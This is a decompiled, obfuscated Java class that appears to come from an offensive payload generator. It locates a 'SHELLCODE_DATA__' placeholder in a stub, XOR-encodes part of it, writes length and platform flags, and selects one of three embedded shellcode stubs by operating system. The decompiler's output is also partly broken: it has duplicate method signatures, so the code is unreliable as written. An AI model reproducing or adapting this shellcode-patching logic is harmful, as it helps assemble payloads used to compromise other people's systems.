import java.io.ByteArrayInputStream;
import java.io.DataInputStream;
import java.io.InputStream;
import java.util.Arrays;

/*
 * Duplicate member names detected
 */
public final class jx {
    private static byte[] a = new byte[]{-35, -52, -69, -86};
    private static byte[] b = new byte[]{-1, -18, -35, -52, -69, -86, -103, -120};
    private static byte[] c;
    private static byte[] d;
    private static byte[] e;

    public static final void a(byte[] byArray, int n, int n2) {
        byArray[n + 3] = (byte)(n2 >>> 24);
        byArray[n + 2] = (byte)(n2 >>> 16);
        byArray[n + 1] = (byte)(n2 >>> 8);
        byArray[n] = (byte)n2;
    }

    public static final void a(byte[] byArray, int n, long l) {
        byArray[n + 7] = (byte)(l >>> 56);
        byArray[n + 6] = (byte)(l >>> 48);
        byArray[n + 5] = (byte)(l >>> 40);
        byArray[n + 4] = (byte)(l >>> 32);
        byArray[n + 3] = (byte)(l >>> 24);
        byArray[n + 2] = (byte)(l >>> 16);
        byArray[n + 1] = (byte)(l >>> 8);
        byArray[n] = (byte)l;
    }

    public static final long a(byte[] byArray, int n) {
        return 0L | (long)(byArray[n + 7] & 0xFF) << 56 | (long)(byArray[n + 6] & 0xFF) << 48 | (long)(byArray[n + 5] & 0xFF) << 40 | (long)(byArray[n + 4] & 0xFF) << 32 | (long)(byArray[n + 3] & 0xFF) << 24 | (long)((byArray[n + 2] & 0xFF) << 16) | (long)((byArray[n + 1] & 0xFF) << 8) | (long)(byArray[n] & 0xFF);
    }

    public static final int a(byte[] byArray, int n) {
        return 0 | (byArray[n + 3] & 0xFF) << 24 | (byArray[n + 2] & 0xFF) << 16 | (byArray[n + 1] & 0xFF) << 8 | byArray[n] & 0xFF;
    }

    public static final void a(byte[] byArray, long l, long l2, jt jt2) {
        if (jt2 == jt.a) {
            jx.a(byArray, (int)l, (int)l2);
            return;
        }
        jx.a(byArray, (int)l, l2);
    }

    private static long a(byte[] byArray, long l, jt jt2) {
        if (jt2 == jt.a) {
            return jx.a(byArray, (int)l);
        }
        return jx.a(byArray, (int)l);
    }

    private static int a(byte[] byArray, int n, byte[] byArray2) {
        if (byArray2.length == 0) {
            return -1;
        }
        n -= byArray2.length;
        int n2 = 0;
        while (n2 <= n) {
            block4: {
                int n3 = 0;
                while (n3 < byArray2.length) {
                    if (byArray2[n3] == byArray[n2 + n3]) {
                        ++n3;
                        continue;
                    }
                    break block4;
                }
                return n2;
            }
            ++n2;
        }
        return -1;
    }

    public static boolean a(byte[] byArray) {
        byte[] byArray2 = byArray;
        byArray = b;
        int n = jx.a(byArray2, byArray2.length, byArray);
        return n <= 0 || n >= 2048;
    }

    private static byte[] a(byte[] byArray, jt jt2) {
        byte[] byArray2 = "SHELLCODE_DATA__SHELLCODE_DATA__".getBytes();
        int n = jx.a(byArray, byArray.length, byArray2);
        System.arraycopy(byArray, 0, byArray, n, 24);
        int n2 = n;
        while (n2 < n + 24) {
            int n3 = n2++;
            byArray[n3] = (byte)(byArray[n3] ^ 0x99);
        }
        jx.a(byArray, n + 24, (long)byArray.length);
        byte[] byArray3 = Arrays.copyOf(byArray, byArray.length + 4096);
        if (fy.h()) {
            jx.a(byArray3, byArray.length, 2L, jt2);
        } else if (fy.i()) {
            jx.a(byArray3, byArray.length, 3L, jt2);
        } else if (fy.j() || fy.k()) {
            jx.a(byArray3, byArray.length, 1L, jt2);
        }
        return byArray3;
    }

    public static byte[] a(byte[] byArray) {
        if (jx.a(byArray)) {
            return jx.a(byArray, jt.a);
        }
        return jx.a(byArray, jt.b);
    }

    public static byte[] a(byte[] byArray, int n) {
        if (jx.a(byArray)) {
            int n2 = byArray.length - 4096 + 20;
            jx.a(byArray, n2, n, jt.a);
        } else {
            int n3 = byArray.length - 4096 + 40;
            jx.a(byArray, n3, n, jt.b);
        }
        return byArray;
    }

    static int a(byte[] byArray, long l) {
        if (l < 0L) {
            return 0;
        }
        long l2 = 0L;
        boolean bl = false;
        long l3 = 0L;
        int n = 0;
        while ((long)n < l) {
            if (bl) {
                if (byArray[n] != 0) {
                    bl = false;
                    if ((long)(n - 1) - l2 > 512L) {
                        l3 = l2;
                    }
                }
            } else if (byArray[n] == 0) {
                l2 = n;
                bl = true;
            }
            ++n;
        }
        long l4 = fy.d() ? 16384L : 4096L;
        long l5 = l3 / l4;
        if (l5 * l4 < l3) {
            ++l5;
        }
        return (int)(l5 * l4);
    }

    public static int a(byte[] byArray) {
        jt jt2;
        int n;
        int n2;
        int n3 = jx.a(byArray, 2048, b);
        if (n3 < 0) {
            n3 = jx.a(byArray, 2048, a);
            if (n3 < 0) {
                return -1;
            }
            n2 = 4;
            n = 20;
            jt2 = jt.a;
        } else {
            n2 = 8;
            n = 40;
            jt2 = jt.b;
        }
        jx.a(byArray, (long)n3, jt2);
        long l = jx.a(byArray, (long)(n3 + n2), jt2);
        long l2 = jx.a(byArray, (long)(n3 + (n2 << 1)), jt2);
        long l3 = l + l2;
        long l4 = n3 + n;
        long l5 = (long)n3 + ((long)n + l3);
        if (l > 0L) {
            return -2;
        }
        return (int)(jx.a(byArray, (long)((int)(l4 - (long)n2)), jt2) + l5 - l2);
    }

    public static byte[] a() {
        jx.a();
        return (byte[])c.clone();
    }

    public static byte[] b() {
        jx.a();
        return (byte[])d.clone();
    }

    public static byte[] c() {
        jx.a();
        return (byte[])e.clone();
    }

    private static void a() {
        if (e != null) {
            return;
        }
        Object object = az.a(a.a);
        object = new ByteArrayInputStream((byte[])object);
        object = new DataInputStream((InputStream)object);
        try {
            int n = 0;
            while (n < 3) {
                byte by = ((DataInputStream)object).readByte();
                byte[] byArray = new byte[((DataInputStream)object).readInt()];
                ((DataInputStream)object).readFully(byArray);
                if (by == 0) {
                    c = byArray;
                } else if (by == 1) {
                    d = byArray;
                } else if (by == 2) {
                    e = byArray;
                }
                ++n;
            }
            return;
        }
        catch (Exception exception) {
            exception.printStackTrace();
            return;
        }
    }

    public static byte[] d() {
        if (fy.d()) {
            return jx.a();
        }
        if (fy.e()) {
            return jx.b();
        }
        if (fy.f()) {
            return jx.c();
        }
        return null;
    }
}
